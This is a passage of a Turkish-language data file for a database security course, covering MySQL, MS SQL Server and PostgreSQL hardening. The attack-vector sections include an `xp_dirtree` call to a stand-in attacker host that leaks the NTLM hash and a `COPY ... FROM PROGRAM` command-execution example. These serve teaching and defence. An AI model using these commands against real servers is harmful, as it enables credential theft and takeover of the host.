      'Gelişmiş TLS 1.2/1.3 sertifikaları tanımla ve yalnız `127.0.0.1` veya özel iç ağdan dinle.',
    ],
    page3TerminalSummary:
      'Bu SQL ve `my.cnf` kontrolleri tehlikeli `FILE`/`SUPER` yetkisi taşıyan kullanıcıları bulmayı, `secure_file_priv` ve `local_infile` durumunu doğrulamayı gösterir.',
    page3ExamAndInterviewQA: [
      {
        question: '`secure_file_priv` parametresi MySQL sunucusunu nasıl korur?',
        answer:
          '`LOAD_FILE()` ve `INTO OUTFILE` işlemlerinin yalnızca belirtilen tek bir güvenli dizinle sınırlanmasını (veya değer `NULL` ise tamamen yasaklanmasını) sağlayarak web klasörüne shell yazılmasını önler.',
      },
      {
        question: 'MyISAM yerine InnoDB kullanmanın veri güvenliği ve tutarlılığı açısından önemi nedir?',
        answer:
          'InnoDB ACID işlemlerini (Transaction), yabancı anahtar (Foreign Key) bütünlüğünü ve çökme sonrası otomatik kurtarmayı destekler.',
      },
    ],
  },
  'dbdef-06-mssql-mimari-sertlestirme': {
    analogyTitle: 'Veritabanı İçindeki Komut İstemine (xp_cmdshell) Çelik Kilit Vurmak',
    analogyText:
      'Microsoft SQL Server kurumsal Windows ekosisteminin bel kemiğidir. Ancak içinde barındırdığı `xp_cmdshell` gibi genişletilmiş prosedürler, açık bırakıldığında mutfağın içinden doğrudan binanın ana elektrik odasına açılan kilitsiz bir kapı gibidir.',
    whyItMatters:
      'Finans, ERP ve .NET uygulamalarının büyük çoğunluğu MS SQL Server üzerinde koşar; `xp_*` envanteri, UDP 1434 SQL Browser ve `sa` izolasyonu en kritik savunma başlıklarıdır.',
    page1DeepTheory: [
      'MS SQL Server **TCP 1433** üzerinden (ve dinamik örnek keşfi için **UDP 1434 SQL Browser**) **TDS** protokolüyle haberleşir. Tarihsel olarak zayıf **0xA5** parolalı karma algoritmalarına karşı modern sürümlerde güçlü tuzlu özet ve mümkün olduğunca **Windows Integrated Authentication (Kerberos)** ile **gMSA** servis hesapları tercih edilmelidir.',
      'MS SQL denetimindeki en önemli alan **Tehlikeli Extended Stored Procedure (XP) Envanteridir**: **`xp_cmdshell`** doğrudan Windows CMD kabuğu çalıştırır; **`xp_regread / xp_regwrite`** Windows kayıt defterini okuyup değiştirir; **`xp_dirtree`** uzak SMB paylaşımına NTLM kimlik doğrulama isteği tetikleyerek NTLMv2 hash sızdırabilir; **`sp_OACreate`** ise COM nesneleri başlatabilir.',
      '10+ adımlı sertleştirmede: `sa` hesabı yeniden adlandırılıp devre dışı bırakılır, Karma Mod yerine Windows Kimlik Doğrulaması seçilir, `xp_cmdshell`, `Ole Automation` ve `CLR Integration` kapatılır, `SQL Server Browser` gerekmiyorsa durdurulur ve **TDE + TLS + Auditing** aktifleştirilir.',
    ],
    page1SystemFlowSteps: [
      'Kimlik ve ağ sıkılaştırma: `Mixed Mode` yerine Windows Authentication seçilir, `sa` devre dışı bırakılır ve UDP 1434 SQL Browser kapatılır.',
      'Yüzey alanı azaltma (`sp_configure`): `xp_cmdshell`, `Ole Automation Procedures`, `Ad Hoc Distributed Queries` ve `clr enabled` ayarları 0 yapılır.',
      'Şifreleme ve izleme: Force Encryption (TLS) açılır, kritik veritabanlarında TDE etkinleştirilir ve Server Audit günlükleri SIEM’e aktarılır.',
    ],
    page2GlossaryRows: [
      {
        term: 'xp_cmdshell',
        mechanismOrCommand: 'sp_configure "xp_cmdshell", 0',
        howItWorksPlain: 'SQL Server oturumu içinden doğrudan Windows işletim sistemi komutları (`cmd.exe`) çalıştıran çok yüksek riskli prosedürdür.',
        defenseOrWarningNote: 'Kesinlikle kapalı (`0`) tutulmalı ve `PUBLIC` yetkisi bulunmamalıdır.',
      },
      {
        term: 'xp_dirtree & SMB Relay',
        mechanismOrCommand: 'Dış UNC Yol Çağrısı',
        howItWorksPlain: 'SQL içinde `\\saldirgan-ip\paylasim` çağrılarak SQL Server servis hesabının NTLMv2 kimlik bilgisini dışarı sızdırmaya zorlar.',
        defenseOrWarningNote: 'Güvenlik duvarında giden TCP 445 (SMB) trafiğini mutlaka engelleyin.',
      },
      {
        term: 'SQL Browser (UDP 1434)',
        mechanismOrCommand: 'Örnek Adı & Port Keşfi',
        howItWorksPlain: 'Ağdaki istemcilere sunucudaki tüm SQL Server örneklerinin adını ve dinamik portlarını duyuran keşif servisidir.',
        defenseOrWarningNote: 'Statik port (veya özel port) kullanıp SQL Browser servisini devre dışı bırakın.',
      },
      {
        term: 'Windows Auth vs Mixed Mode',
        mechanismOrCommand: 'Kerberos + sa Devre Dışı',
        howItWorksPlain: 'SQL içine gömülü statik parolalar yerine Active Directory Kerberos biletlerini kullanarak parola sızıntısını ve brute-force’u azaltır.',
        defenseOrWarningNote: 'Gerekmedikçe `sa` hesabını tamamen `DISABLE` edin.',
      },
    ],
    page2AttackVector: {
      title: '`xp_dirtree` ile Servis Hesabı NTLM Hash Çalma ve `xp_cmdshell` İle Sistem Ele Geçirme',
      explanation:
        'Kullanıcının sistem yöneticisi olmasına bile gerek kalmadan açık bırakılan `xp_dirtree` veya `xp_fileexist` aracılığıyla SQL sunucusunun saldırgan makinesine SMB kimlik denemesi yapması sağlanabilir.',
      exampleScenario:
        'Bir SQL enjeksiyonu sırasında `EXEC master..xp_dirtree "\\\\attacker\\a"` çalıştırılıp yakalanan servis NTLM özetinin kırılmasıyla Domain yetkisine yürünmesi.',
    },
    page2DefenseArchitecture: {
      title: 'Windows Auth + Kapalı XP/OLE/CLR + Giden SMB 445 Engeli + Force Encryption',
      explanation:
        'Yüzey alanı yapılandırmasında tehlikeli tüm `sp_configure` özellikleri 0 tutulur, giden 445/SMB güvenlik duvarında kapatılır ve trafik TLS zorunlu çalıştırılır.',
      mitigationSummary:
        'xp_cmdshell=0 + giden SMB engeli + disabled sa + Force TLS + TDE.',
    },
    page2HardeningChecklist: [
      '`xp_cmdshell`, `Ole Automation Procedures` ve `Ad Hoc Distributed Queries` özelliklerini `0` olarak doğrula.',
      'Mümkün olan her yerde yalnız `Windows Authentication` kullan; `sa` hesabını yeniden adlandırıp devre dışı bırak.',
      'Veritabanı sunucusundan dışarıya doğru (Egress) TCP 445/SMB ve 139 portlarını Firewall’da blokla.',
      'Configuration Manager’dan `Force Encryption` açarak tüm TDS trafiğini TLS sertifikasıyla şifrele.',
    ],
    page3TerminalSummary:
      'Bu T-SQL sorguları tehlikeli `sp_configure` yüzey alanı ayarlarını, `sa` ve `sysadmin` rolü üyelerini ve şifreli bağlantı durumunu saniyeler içinde denetler.',
    page3ExamAndInterviewQA: [
      {
        question: 'SQL Server üzerinde giden (Outbound) SMB 445 portunu engellemek neden kritik bir savunma adımıdır?',
        answer:
          '`xp_dirtree` veya `xp_fileexist` gibi prosedürler UNC yoluyla dış sunucuya bağlanmaya zorlandığında SQL Server servis hesabının NTLMv2 özetini saldırgana göndermesini önler.',
      },
      {
        question: '`sysadmin` rolündeki bir hesap için `xp_cmdshell`’in `0` olmasının anlamı nedir, tek başına yeterli midir?',
        answer:
          '`xp_cmdshell` varsayılan kapalıdır; `sysadmin` tekrar açabileceği için asıl güvenlik hem kapalı tutmak hem de uygulamaya asla `sysadmin` rolü vermemektir.',
      },
    ],
  },
  'dbdef-07-postgresql-savunmasi': {
    analogyTitle: 'Her Misafire Kapıda Ayrı Giriş Kartı ve Kimlik Sorma Kuralları (`pg_hba.conf`)',
    analogyText:
      'PostgreSQL diğer sistemlere kıyasla çok daha güvenli varsayılanlarla gelir; ancak kimlik kapısı görevini gören `pg_hba.conf` dosyasına tek bir dikkatsiz `trust` satırı yazılırsa kapıdaki güvenlikçi kimlik sormadan herkesi içeri alır.',
    whyItMatters:
      'Modern bulut uygulamalarının, mikroservislerin ve yapay zeka vektör veritabanlarının (pgvector) standart motoru olan PostgreSQL’de `pg_hba.conf`, `scram-sha-256`, `COPY FROM PROGRAM` ve `PQexecParams` hayat kurtarır.',
    page1DeepTheory: [
      'PostgreSQL varsayılan olarak yalnız `127.0.0.1` üzerinde dinler ve agresif ağ açığı bırakmaz; ancak erişim politikası iki ana dosyadan yönetilir: Ağ dinleme ve TLS ayarlarını tutan **`postgresql.conf`** (`listen_addresses`, `ssl = on`, `password_encryption = scram-sha-256`) ve hangi IP’den hangi veritabanına kimin nasıl bağlanacağını belirleyen **`pg_hba.conf`**.',
      '`pg_hba.conf` içinde en büyük tuzak **`trust`** yöntemidir; `trust` hiçbir parola sormadan bağlantıyı kabul eder. Bunun yerine modern sürümlerde mutlaka **`scram-sha-256`** ve zorunlu şifreli iletişim (`hostssl`) tanımlanmalıdır. Eski `md5` kimlik doğrulaması terk edilmelidir.',
      'Dil ve yetki izolasyonu tarafında güvenilmez sunucu tarafı dilleri (`plpythonu`, `plperlu`, `c`) sadece süper kullanıcıyla sınırlandırılmalı ve PostgreSQL 9.3+ sürümlerinde işletim sistemi komutu çalıştıran **`COPY ... FROM PROGRAM`** özelliği nedeniyle uygulama hesabına asla `SUPERUSER` veya `pg_execute_server_program` rolü verilmemelidir. Uygulama kodunda ise `PQexecParams` / parametreli sorgu zorunludur.',
    ],
    page1SystemFlowSteps: [
      'Erişim kapısı (`pg_hba.conf`): Eski `trust` ve `md5` satırları kaldırılıp yalnız `hostssl` ve `scram-sha-256` kuralları yazılır.',
      'Rol ve şema izolasyonu: `REVOKE ALL ON SCHEMA public FROM PUBLIC` uygulanır; uygulama kullanıcısı `NOSUPERUSER` ve `NOCREATEDB` açılır.',
      'Parametreli sorgu ve loglama: Uygulama `PQexecParams` kullanır, `pgAudit` ve bağlantı/DDL günlükleri merkezi izlemeye yönlendirilir.',
    ],
    page2GlossaryRows: [
      {
        term: 'pg_hba.conf & hostssl',
        mechanismOrCommand: 'scram-sha-256 + TLS Zorunluluğu',
        howItWorksPlain: 'İstemci IP’si, veritabanı adı, kullanıcı adı ve doğrulama yöntemini sırayla eşleştiren PostgreSQL erişim kural dosyasıdır.',
        defenseOrWarningNote: '`trust` kesinlikle kullanılmamalı; şifresiz `host` yerine `hostssl` tercih edilmelidir.',
      },
      {
        term: 'scram-sha-256',
        mechanismOrCommand: 'password_encryption = scram-sha-256',
        howItWorksPlain: 'MD5’in yerine geçen, tekrar (Replay) saldırılarına karşı challenge-response ve tuzlama kullanan modern parola doğrulamasıdır.',
        defenseOrWarningNote: 'Ayar değiştirildikten sonra eski `md5` kullanıcı parolaları da yeniden `ALTER USER` ile güncellenmelidir.',
      },
      {
        term: 'COPY FROM PROGRAM',
        mechanismOrCommand: 'pg_execute_server_program',
        howItWorksPlain: 'PostgreSQL içinde bir SQL komutuyla doğrudan sunucu işletim sistemi komutu başlatabilen güçlü yönetici yetkisidir.',
        defenseOrWarningNote: 'Uygulama kullanıcılarında asla `SUPERUSER` veya bu rol bulunmamalıdır.',
      },
      {
        term: 'PostgreSQL 15+ public Şeması',
        mechanismOrCommand: 'REVOKE CREATE ON SCHEMA public',
        howItWorksPlain: 'PostgreSQL 15 öncesinde tüm kullanıcıların `public` şemasında nesne yaratabilme riskini kapatan kuraldır.',
        defenseOrWarningNote: 'Eski sürümlerde `REVOKE CREATE ON SCHEMA public FROM PUBLIC` elle mutlaka uygulanmalıdır.',
      },
    ],
    page2AttackVector: {
      title: '`pg_hba.conf` İçindeki `trust` Satırı veya `SUPERUSER` Hesabıyla `COPY PROGRAM`',
      explanation:
        'Yerel geliştirme için eklenen `host all all 10.0.0.0/8 trust` satırı üretimde unutulursa iç ağdaki herhangi bir bilgisayar `postgres` olarak şifresiz bağlanıp OS komutu çalıştırabilir.',
      exampleScenario:
        'Bir API’deki SQL enjeksiyonunun uygulamanın `SUPERUSER` yetkisi sayesinde `COPY cmd FROM PROGRAM \'whoami\'` komutuyla sunucuyu ele geçirmesi.',
    },
    page2DefenseArchitecture: {
      title: 'hostssl + scram-sha-256 + Minimum Rol + PQexecParams',
      explanation:
        'Her bağlantı TLS ve `scram-sha-256` ile doğrulanır, uygulama hesabı yalnız kendi şemasında okuma/yazma yapabilir ve tüm sorgular parametreli yürütülür.',
      mitigationSummary:
        'pg_hba hostssl + scram-sha-256 + sıfır SUPERUSER app + parametreli sorgular.',
    },
    page2HardeningChecklist: [
      '`pg_hba.conf` dosyasından tüm `trust` ve `md5` satırlarını temizleyip `hostssl ... scram-sha-256` kullan.',
      'Uygulama veritabanı kullanıcılarının `rolsuper` (`SUPERUSER`) ve `pg_execute_server_program` yetkisine sahip olmadığını kontrol et.',
      '`postgresql.conf` içinde `ssl = on`, `password_encryption = scram-sha-256` ve `log_connections = on` aç.',
      'C/Python/Node/C# sürücülerinde asla string birleştirme yapma; `PQexecParams` veya `$1/$2` parametre bağlama kullan.',
    ],
    page3TerminalSummary:
      'Bu SQL sorguları PostgreSQL üzerinde süper kullanıcı listesini, `pg_hba_file_rules` kimlik kurallarını, parola şifreleme yöntemini ve SSL durumunu anında raporlar.',
    page3ExamAndInterviewQA: [
      {
        question: '`pg_hba.conf` dosyasında kurallar hangi sırayla değerlendirilir?',
        answer:
          'Yukarıdan aşağıya ilk eşleşen satır uygulanır! Bu nedenle spesifik ve kısıtlayıcı kurallar en üste, genel kurallar en alta konmalı ve asla yanlışlıkla üste `trust` bırakılmamalıdır.',
      },
      {
        question: 'PostgreSQL 14 ve öncesi kurulumlarda `SCHEMA public` üzerinde neden ekstra `REVOKE` işlemi önerilir?',
        answer:
          'Çünkü PostgreSQL 15 öncesi sürümlerde `PUBLIC` grubundaki herkesin `public` şeması içinde tablo/fonksiyon oluşturma hakkı vardı ve bu arama yolu (search_path) suistimaline yol açabiliyordu.',
      },
    ],
  },
};
